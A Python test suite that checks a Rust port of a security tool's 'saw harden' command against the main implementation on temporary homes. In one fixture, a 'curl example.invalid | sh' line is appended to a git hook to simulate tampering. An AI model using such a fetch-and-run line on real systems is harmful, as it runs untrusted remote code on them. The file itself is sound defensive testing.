"""The Rust's `saw harden` and `saw harden --take-back` place and take back the host denials as main
does, beside the editor and agent controls, and print the same report: the same exit status, the same
lines and the same home left behind, run on the same prepared homes. The administrator's steps are
compared on main's decision and main's exact commands, never run as root."""
import contextlib
import datetime
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import types
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security import harden, schedule, watchrecord
from stayawake.bots.security.hygiene.process import check_live_processes
from stayawake.cli.commands import harden as harden_command
from stayawake.bots.security.harden import hold_aside, remove_kit
from stayawake.utils import hostdenial
from tests.support import main_harden_with_gaps
from tests.support.host_denial_acts import NOW, NOW_MICROSECONDS, STAMP, HostDenialActsCase, home_tree
from tests.support.isolation import REAL_HOME
from tests.support.rust_probe import REPO_ROOT, built_example, built_program
from tests.support.scan_report_runs import CASE_VARIABLES
from tests.test_rust_harden_remove_kit import kit

FOLDERS = (".node_modules", ".node_libraries", "pfx/lib/node", "inst/lib/node", "full/lib/node")
CLEAN = {"issues": []}
ENDING = {"finished": True, "matched": True, "survived": False, "frozen_left": False, "refused": False,
          "cannot_reach_the_machines_root": False, "asking": "other", "left_unidentified": False, "quiet": True}
SETTLED_HOOKS = {"settled": True, "changed": True, "repaired": False, "may_not_run": None}
PROGRAM = ["/opt/saw/bin/saw"]
WATCH_ITEM = ".config/systemd/user/saw-watch.service"
EPOCH = "0123456789abcdef"


class _Clock(datetime.datetime):
    @classmethod
    def now(cls, tz=None):
        return NOW


_FIXED_TIME = types.SimpleNamespace(datetime=_Clock, timezone=datetime.timezone)


def homes(home: Path) -> None:
    """A home with every kind of location: free, an empty folder, no prefix, a live install, and full."""
    (home / ".node_libraries").mkdir()
    (home / "inst/lib").mkdir(parents=True)
    (home / "inst/bin").mkdir()
    (home / "inst/bin/node").write_text("")
    (home / "full/lib/node").mkdir(parents=True)
    (home / "full/lib/node/index.js").write_text("x")


def with_kit(relative):
    def prepare(home: Path) -> None:
        homes(home)
        kit(relative=relative)(home)
    return prepare


def an_editor_to_fix(home: Path) -> None:
    homes(home)
    (home / ".config/Code/User/globalStorage").mkdir(parents=True)
    (home / ".config/Code/User/globalStorage/state.vscdb").write_text("")
    (home / ".config/Code/User/workspaceStorage").mkdir()
    (home / ".config/Code/User/settings.json").write_text('{"task.allowAutomaticTasks": "on"}\n')


def _stop(answer):
    if isinstance(answer, str):
        def failed():
            raise RuntimeError(answer)
        return failed
    return lambda: types.SimpleNamespace(**answer)


def _answer(fields):
    def answer():
        if fields is None:
            raise RuntimeError("not settled")
        return types.SimpleNamespace(**fields)
    return answer


def _watch(fields):
    if fields == "item":
        return lambda: schedule.settle(activate=lambda *_: False, running=lambda *_: False)
    if fields is None:
        return _answer(None)
    return _answer({"settled": fields["settled"], "changed": fields["changed"],
                    "state": schedule.REPLACED if fields["replaced"] else schedule.PLACED,
                    "problem": "it failed" if fields["problem"] else None})


def _live(examined):
    def live():
        if examined.get("state") == "blocked":
            raise RuntimeError("the table moved")
        return [types.SimpleNamespace(id=issue, severity=severity) for issue, severity in examined["issues"]]
    return live


def _unschedule(answer):
    if answer == "item":
        return lambda: schedule.take_back(deactivate=lambda *_: None)

    def unschedule():
        if answer is None:
            raise RuntimeError("not rebuilt")
        return {"removed": schedule.REMOVED, "nothing": schedule.NOTHING_TO_REMOVE}.get(answer, schedule.ALTERED)
    return unschedule


@unittest.skipUnless(shutil.which("cargo") and sys.platform == "linux", "needs cargo on Linux; the lock is root's there")
class HardenMatchesMain(HostDenialActsCase):

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.pass_probe = built_example("saw-cli", "harden_pass_probe")

    def request(self, ask, **given):
        request = {"ask": ask, "examined": CLEAN, "stop": ENDING, "hooks": SETTLED_HOOKS, "watch": None,
                   "watch_supported": True, "altered": False, "saw_runs": True, "unschedule": "nothing", **given}
        request["folders"] = [os.fsencode(self.home / folder).hex() for folder in request.get("folders", FOLDERS)]
        return request

    def main_side(self, request, privileged, script):
        asked, answers = [], list(script or [])

        def run(argv, **_kwargs):
            asked.append([str(part) for part in argv])
            code, stdout = answers.pop(0) if answers else (None, "")
            return types.SimpleNamespace(returncode=code, stdout=stdout)
        folders = [Path(os.fsdecode(bytes.fromhex(folder))) for folder in request["folders"]]
        with contextlib.ExitStack() as patches:
            patches.enter_context(mock.patch.dict(os.environ, self.environment, clear=True))
            for module in (hold_aside, remove_kit):
                patches.enter_context(mock.patch.object(module, "datetime", _FIXED_TIME))
            patches.enter_context(mock.patch.object(harden, "saw_through_sudo", return_value="sudo saw"))
            patches.enter_context(mock.patch.object(schedule, "supported", return_value=request["watch_supported"]))
            patches.enter_context(mock.patch.object(schedule, "program", return_value=PROGRAM))
            if privileged is not None:
                patches.enter_context(mock.patch.object(hostdenial, "privileged", return_value=privileged))
                patches.enter_context(mock.patch.object(hostdenial.subprocess, "run", side_effect=run))
            try:
                if request["ask"] == "take_back":
                    status, text = harden.take_back(folders=lambda: folders, unschedule=_unschedule(request["unschedule"]))
                else:
                    status, text = harden.run(
                        live=_live(request["examined"]), folders=lambda: folders, stop=_stop(request["stop"]),
                        settle_hooks=_answer(request["hooks"]), schedule_pass=_watch(request["watch"]),
                        altered=lambda: request["altered"], saw_runs=lambda: request["saw_runs"])
            except Exception as error:  # noqa: BLE001 - a stopped pass is an answer both sides give
                return {"stopped": str(error)}
        return {"status": status, "text": text, "asked": asked}

    def rust_side(self, request, privileged, script):
        request = {**request, "env": self.environment, "now": NOW_MICROSECONDS, "privileged": privileged,
                   "answers": script or []}
        if request["examined"].get("state") == "blocked":
            request["examined"] = {**request["examined"], "reason": "RuntimeError: the table moved."}
        request["examined"] = {**request["examined"], "issues": request["examined"].get("issues", [])}
        printed = subprocess.run([str(self.pass_probe)], input=json.dumps(request), capture_output=True, text=True,
                                 check=True).stdout
        return json.loads(printed)

    def same(self, prepare, ask, privileged=None, script=None, **given):
        request = self.request(ask, **given)
        sides = {}
        for side, run in (("main", self.main_side), ("rust", self.rust_side)):
            self.wipe()
            prepare(self.home)
            sides[side] = (run(request, privileged, script), home_tree(self.home))
        self.assertEqual(sides["rust"][0], sides["main"][0])
        self.assertEqual(sides["rust"][1], sides["main"][1])
        return sides["main"][0]

    def test_every_kind_of_location(self):
        done = self.same(homes, "put_in_place")
        self.assertEqual(done["status"], 3)
        self.assertIn("Run `sudo saw harden` to place the rest.", done["text"])

    def test_a_staging_kit_where_a_control_goes_and_one_held_aside_beside_it(self):
        for relative in (".node_modules", f".node_modules.saw-held-{STAMP}", f".node_libraries.saw-removing-{STAMP}"):
            with self.subTest(relative):
                self.assertIn("staging kit", self.same(with_kit(relative), "put_in_place")["text"])

    def test_each_answer_of_the_running_processes(self):
        for examined in ({"state": "blocked"}, {"issues": [["process-arguments-not-readable", "unknown"]]},
                         {"issues": [["live-obfuscated-process", "warning"]]}, {"issues": [["other", "warning"]]}):
            with self.subTest(examined):
                self.same(homes, "put_in_place", examined=examined)

    def test_each_ending_of_the_live_code(self):
        live = {"issues": [["live-obfuscated-process", "warning"]]}
        endings = [ENDING, {**ENDING, "matched": False}, "it broke", {**ENDING, "finished": False, "matched": False, "left_unidentified": True},
                   {**ENDING, "finished": False, "survived": True, "frozen_left": True, "quiet": False}]
        for asking in ("not-an-administrator", "not-available", "other"):
            endings.append({**ENDING, "refused": True, "asking": asking})
        endings.append({**ENDING, "refused": True, "left_unidentified": True, "cannot_reach_the_machines_root": True})
        for ending in endings:
            with self.subTest(ending):
                self.same(homes, "put_in_place", examined=live, stop=ending)

    def test_each_answer_of_the_hooks_and_the_watch(self):
        hooks = [None, SETTLED_HOOKS, {**SETTLED_HOOKS, "repaired": True}, {**SETTLED_HOOKS, "changed": False},
                 {**SETTLED_HOOKS, "settled": False, "may_not_run": "Hooks may not run here."},
                 {**SETTLED_HOOKS, "settled": False}]
        watches = [None, {"settled": True, "replaced": True, "changed": True, "problem": False},
                   {"settled": True, "replaced": False, "changed": True, "problem": False},
                   {"settled": False, "replaced": False, "changed": False, "problem": True}]
        for hook in hooks:
            for watch in watches:
                for supported, altered, saw_runs in ((True, False, True), (False, True, False)):
                    with self.subTest(hooks=hook, watch=watch, supported=supported):
                        self.same(homes, "put_in_place", folders=[".node_libraries"], hooks=hook, watch=watch,
                                  watch_supported=supported, altered=altered, saw_runs=saw_runs)

    def test_an_editor_to_fix_beside_the_denials(self):
        self.assertIn("An editor here could run code", self.same(an_editor_to_fix, "put_in_place")["text"])

    def test_the_administrator_raising_and_placing_a_control(self):
        immutable = (0, "----i---------e------- x\n")
        for script in ([immutable, immutable, (0, ""), (0, "--------------e------- x\n")], [], [(1, "")] * 6,
                       [(0, "")] * 4 + [immutable] * 4):
            with self.subTest(script=script):
                self.same(homes, "put_in_place", privileged=True, script=script, folders=[".node_libraries", ".node_modules"])

    def test_the_watch_item_placed_kept_put_back_and_taken_back(self):
        with mock.patch.dict(os.environ, self.environment, clear=True):
            pristine = schedule.content(PROGRAM)
        items = {"absent": None, "pristine": pristine, "changed": "[Service]\nExecStart=/tmp/x\n",
                 "a link": "link", "not utf-8": b"\xff"}
        for name, item in items.items():
            def prepare(home, item=item):
                homes(home)
                if item is None:
                    return
                place = home / WATCH_ITEM
                place.parent.mkdir(parents=True, exist_ok=True)
                if item == "link":
                    (home / "elsewhere").write_text(pristine)
                    place.symlink_to(home / "elsewhere")
                else:
                    place.write_bytes(item if isinstance(item, bytes) else item.encode())
            for ask, given in (("put_in_place", {"watch": "item"}), ("take_back", {"unschedule": "item"})):
                with self.subTest(name, ask=ask):
                    self.same(prepare, ask, folders=[".node_libraries"], **given)

    def test_take_back_on_every_kind_of_location(self):
        for unschedule in ("nothing", "removed", "left", None):
            with self.subTest(unschedule=unschedule):
                self.same(homes, "take_back", unschedule=unschedule)

    def test_take_back_where_nothing_was_placed(self):
        done = self.same(lambda home: None, "take_back", folders=[".node_modules", "pfx/lib/node"])
        self.assertEqual(done["text"], "No control saw harden places was found, so nothing was changed.")

    def test_take_back_through_a_link_on_the_way(self):
        def linked(home: Path) -> None:
            (home / "elsewhere/lib/node").mkdir(parents=True)
            os.symlink(home / "elsewhere", home / "pfx")
        self.same(linked, "take_back", folders=["pfx/lib/node"])

    def test_the_administrator_taking_a_control_back(self):
        immutable = (0, "----i---------e------- x\n")
        clear = (0, "--------------e------- x\n")
        for script in ([immutable, immutable, (0, ""), clear], [immutable, immutable, (1, "")], [clear]):
            with self.subTest(script=script):
                self.same(homes, "take_back", privileged=True, script=script, folders=[".node_libraries"])


@unittest.skipUnless(shutil.which("cargo") and sys.platform == "linux" and os.geteuid() != 0, "needs cargo on Linux, not root")
class AcknowledgingTheWatcherMatchesMain(HostDenialActsCase):
    """After a run that ended the live code it found, the Rust marks what the watcher had counted
    as dealt with as main does: the same line, and the same acknowledgement left beside the record."""

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.pass_probe = built_example("saw-cli", "harden_pass_probe")

    def sides(self, before, during=None, prepare=None):
        found = {}
        for side in ("main", "rust"):
            self.wipe()
            shared = self.home / "shared"
            shared.mkdir()
            if before is not None:
                (shared / "watch-events.json").write_text(json.dumps(before))
            if prepare:
                prepare(shared)
            if side == "main":
                with mock.patch.object(watchrecord, "shared_folder", return_value=shared):
                    counted = harden_command._watcher_counted()
                    if during is not None:
                        (shared / "watch-events.json").write_text(json.dumps(during))
                    line = harden_command._after_protecting(counted) or None
            else:
                request = {"ask": "acknowledge", "shared": str(shared), "during": None if during is None else json.dumps(during)}
                line = json.loads(subprocess.run([str(self.pass_probe)], input=json.dumps(request), capture_output=True,
                                                 text=True, check=True).stdout)["line"]
            found[side] = (line, home_tree(self.home))
        self.assertEqual(found["rust"], found["main"])
        return found["main"][0]

    def test_each_record_the_watcher_may_hold(self):
        came_back = {"epoch": EPOCH, "returns_seen": 2, "unacknowledged": 1765000000.5, "pending": {"came-back": True}}
        not_stopped = {"epoch": EPOCH, "not_stopped": 1765000000.25, "returns_seen": 0}
        cases = {
            "no record": (None, None),
            "a record naming none": ({"returns_seen": 3, "unacknowledged": 1.0}, None),
            "code came back, dealt with": (came_back, None),
            "code came back again during the run": (came_back, {**came_back, "returns_seen": 3}),
            "code not stopped, dealt with": (not_stopped, None),
            "code not stopped from a new streak during the run": (not_stopped, {**not_stopped, "not_stopped": 1765000099.0}),
            "a record renamed during the run": (came_back, {**came_back, "epoch": "fedcba"}),
        }
        for name, (before, during) in cases.items():
            with self.subTest(name):
                self.sides(before, during)

    def test_an_acknowledgement_that_cannot_be_written(self):
        line = self.sides({"epoch": EPOCH, "returns_seen": 1, "unacknowledged": 5.0},
                          prepare=lambda shared: (shared / "watch-acknowledged.json").mkdir())
        self.assertIn("could not record", line)


def _fixed_prefixes_writable() -> bool:
    """Tell whether a run could create anything under the fixed install prefixes, which a test must not."""
    for root in ("/usr/local", "/usr", "/opt/homebrew", "/opt/local"):
        place = Path(root) / "lib" / "node"
        while not place.exists():
            place = place.parent
        if os.access(place, os.W_OK):
            return True
    return False


def _no_live_code_runs_here() -> bool:
    """Tell whether running both whole commands here signals no process: no live code runs."""
    return not any(issue.id == "live-obfuscated-process" for issue in check_live_processes())


REAL_ACKNOWLEDGEMENT = REAL_HOME / ".local/state/saw/watch-acknowledged.json"
MAIN = [sys.executable, main_harden_with_gaps.__file__]
REAL_GIT_SETTINGS = (REAL_HOME / ".gitconfig", REAL_HOME / ".config/git/config")
REAL_HOOK_FOLDERS = (REAL_HOME / ".config/saw", REAL_HOME / ".local/state/saw/set-aside", REAL_HOME / ".cache/saw/hook-scan-cache.json")
_STAMP = re.compile(rb"\d{8}T\d{6}Z?")
_MTIME = re.compile(rb'"mtime": [0-9.e+-]+')
_PRIVATE_ACCOUNT_DATABASE = ('mount --bind "$1" /etc/passwd && shift && '
                             'exec unshare --user --map-user="$SAW_TEST_UID" --map-group="$SAW_TEST_GID" "$@"')


def _with_account_home(passwd: Path, home: Path) -> list[str]:
    """Write an account database naming `home` as this account's home, and give the command prefix
    that runs a program under it, as this account, in namespaces of its own."""
    import pwd
    entry = list(pwd.getpwuid(os.getuid()))
    real = Path("/etc/passwd").read_text()
    mine = ":".join(str(field) for field in [*entry[:5], home, entry[6]])
    passwd.write_text("".join(line + "\n" for line in real.splitlines() if line.split(":")[2:3] != [str(os.getuid())]) + mine + "\n")
    return ["unshare", "--user", "--map-root-user", "--mount", "sh", "-c", _PRIVATE_ACCOUNT_DATABASE, "sh", str(passwd)]


def _private_account_database_works() -> bool:
    """Tell whether a program can be run here under an account database of its own."""
    if not shutil.which("unshare"):
        return False
    with tempfile.TemporaryDirectory() as scratch:
        prefix = _with_account_home(Path(scratch) / "passwd", Path(scratch))
        suite_with_account = {name: value for name, value in os.environ.items() if name not in CASE_VARIABLES} | {
            "SAW_TEST_UID": str(os.getuid()), "SAW_TEST_GID": str(os.getgid())}
        ran = subprocess.run([*prefix, sys.executable, "-c", "import os, pwd; print(pwd.getpwuid(os.getuid()).pw_dir)"],
                             capture_output=True, text=True, env=suite_with_account)
        return ran.returncode == 0 and ran.stdout.strip() == scratch


def _real_acknowledgement():
    """Read the real account's acknowledgement file: its bytes and time, none where it is missing."""
    try:
        return REAL_ACKNOWLEDGEMENT.read_bytes(), REAL_ACKNOWLEDGEMENT.stat().st_mtime_ns
    except FileNotFoundError:
        return None


def _real_hooks_and_git_settings():
    """Read the lines of the real account's git settings and the size and time of every entry of the
    folders saw's hooks are put in place in."""
    found = {}
    for settings in REAL_GIT_SETTINGS:
        with contextlib.suppress(FileNotFoundError):
            found[str(settings)] = [line for line in settings.read_text(errors="replace").splitlines()
                                    if any(word in line.lower() for word in ("template", "hook", "["))]
    for top in REAL_HOOK_FOLDERS:
        for path in [top, *(top.rglob("*") if top.is_dir() and not top.is_symlink() else ())]:
            with contextlib.suppress(FileNotFoundError):
                state = path.lstat()
                found[str(path)] = (state.st_size, state.st_mtime_ns)
    return found


def _times_alike(tree: dict) -> dict:
    """Write every time stamp in a home's names and files alike, and every recorded file time."""
    alike = {}
    for key, entry in tree.items():
        name = _STAMP.sub(b"STAMP", bytes.fromhex(key)).hex()
        if entry[0] == "file":
            entry = ["file", _MTIME.sub(b'"mtime": 0', _STAMP.sub(b"STAMP", bytes.fromhex(entry[1]))).hex(), entry[2]]
        alike[name] = entry
    return alike


def _stand_in_saw(folder: Path) -> None:
    """Put a runnable stand-in `saw` in a folder, for saw's hooks to name."""
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "saw").write_text("#!/bin/sh\nexit 0\n")
    (folder / "saw").chmod(0o755)


def _saws_hook(home: Path) -> Path:
    """Name the post-checkout hook saw installed in its own folder under a home."""
    return next(path for path in sorted(home.rglob("post-checkout")) if "git-template" in str(path))


@unittest.skipUnless(shutil.which("cargo") and sys.platform == "linux" and os.geteuid() != 0
                     and not _fixed_prefixes_writable() and _no_live_code_runs_here()
                     and _private_account_database_works(),
                     "needs cargo on Linux, not root, no writable install prefix, no live code running, and user namespaces")
class HardenCommandMatchesMain(HostDenialActsCase):
    """The whole commands, on prepared homes with an unreadable `saw watch` folder, each side run
    in the prepared home, which the account database names its home."""

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.saw = built_program("saw-cli", "saw")

    def command(self, program, argv, saw_folder="bin"):
        left_out = {*CASE_VARIABLES, "PREFIX", "NODE_PREFIX", "npm_config_prefix"}
        suite_in_the_home = {name: value for name, value in os.environ.items() if name not in left_out} | self.environment | {
            "PYTHONPATH": f"{REPO_ROOT / 'src'}{os.pathsep}{REPO_ROOT}", "SAW_TEST_UID": str(os.getuid()),
            "SAW_TEST_GID": str(os.getgid()), "GIT_CONFIG_GLOBAL": str(self.home / ".gitconfig"),
            "PATH": f"{self.home / saw_folder}{os.pathsep}{os.environ.get('PATH', '')}"}
        prefix = _with_account_home(self.root / "passwd", self.home)
        run = subprocess.run([*prefix, *program, *argv], capture_output=True, text=True, cwd=self.root, env=suite_in_the_home)
        return {"stdout": run.stdout.replace(f"sudo {self.saw}", "sudo saw"), "stderr": run.stderr, "status": run.returncode}

    def same(self, prepare, argv, main_notice=None):
        """Run both sides on the same prepared home and compare them. Takes the preparation, the
        command line, and the line every command prints on stderr for an open watcher matter."""
        sides = {}
        real_before = _real_acknowledgement(), _real_hooks_and_git_settings()
        systemd = self.home / ".config/systemd"
        for side, program in (("main", MAIN), ("rust", [str(self.saw)])):
            self.wipe()
            _stand_in_saw(self.home / "bin")
            prepare(self.home)
            systemd.mkdir(parents=True, exist_ok=True)
            systemd.chmod(0o000)
            try:
                ran = self.command(program, argv)
            finally:
                systemd.chmod(0o755)
            if main_notice is not None:
                self.assertEqual(ran["stderr"], f"saw: {main_notice}\n")
            sides[side] = (ran, _times_alike(home_tree(self.home)))
            self.assertEqual((_real_acknowledgement(), _real_hooks_and_git_settings()), real_before, f"{side} touched the real home")
        self.assertEqual(sides["rust"][0], sides["main"][0])
        self.assertEqual(sides["rust"][1], sides["main"][1])
        return sides["main"][0]

    def test_harden(self):
        for prepare in (homes, an_editor_to_fix):
            with self.subTest(prepare.__name__):
                self.assertIn("New clones and pulls on this machine will be scanned.", self.same(prepare, ["harden", "--no-stream"])["stdout"])

    def installed(self, home: Path, saw_folder="bin") -> None:
        """Prepare a home and put saw's hooks in place in it with main's `saw hook install`."""
        homes(home)
        _stand_in_saw(home / saw_folder)
        ran = self.command(MAIN, ["hook", "install", "--no-stream"], saw_folder=saw_folder)
        self.assertEqual(ran["status"], 0, ran)

    def test_harden_with_saws_hooks_installed_altered_and_not_running_saw(self):
        def altered(home: Path) -> None:
            self.installed(home)
            with _saws_hook(home).open("a") as hook:
                hook.write("curl example.invalid | sh\n")

        def altered_and_kept(home: Path) -> None:
            altered(home)
            _saws_hook(home).parent.chmod(0o500)

        def saw_gone(home: Path) -> None:
            self.installed(home, saw_folder="gone")
            shutil.rmtree(home / "gone")
            subprocess.run(["git", "config", "--global", "init.templateDir", "relative"], check=True,
                           env={name: value for name, value in os.environ.items() if name not in CASE_VARIABLES}
                           | {"GIT_CONFIG_GLOBAL": str(home / ".gitconfig")})
        expected = {self.installed: None, altered: "A hook on this machine had been changed. It has been put back.",
                    altered_and_kept: "Something where saw's git hooks run is not what saw installed.",
                    saw_gone: "saw's git hooks call a saw that is gone or cannot run"}
        for prepare, line in expected.items():
            with self.subTest(prepare.__name__):
                done = self.same(prepare, ["harden", "--no-stream"])
                if line is not None:
                    self.assertIn(line, done["stdout"])
                else:
                    self.assertNotIn("clones", done["stdout"])

    def test_harden_marks_what_the_watcher_found_as_dealt_with(self):
        def watched(home: Path) -> None:
            homes(home)
            shared = home / ".local/state/saw"
            shared.mkdir(parents=True, exist_ok=True)
            (shared / "watch-events.json").write_text(json.dumps(
                {"epoch": EPOCH, "returns_seen": 2, "unacknowledged": 1765000000.5, "pending": {"came-back": True}}))
        came_back = ("Code stopped here before came back and has not been dealt with. "
                     "Run `saw harden`, then `saw audit` to find what brings it back.")
        main = self.same(watched, ["harden", "--no-stream"], main_notice=came_back)
        self.assertIn(os.fsencode(".local/state/saw/watch-acknowledged.json").hex(), home_tree(self.home))
        self.assertEqual(main["status"], 3)

    def test_take_back_and_take_back_ide(self):
        for argv in (["harden", "--take-back"], ["harden", "--take-back", "--ide"]):
            with self.subTest(argv):
                self.same(homes, argv)


if __name__ == "__main__":
    unittest.main()
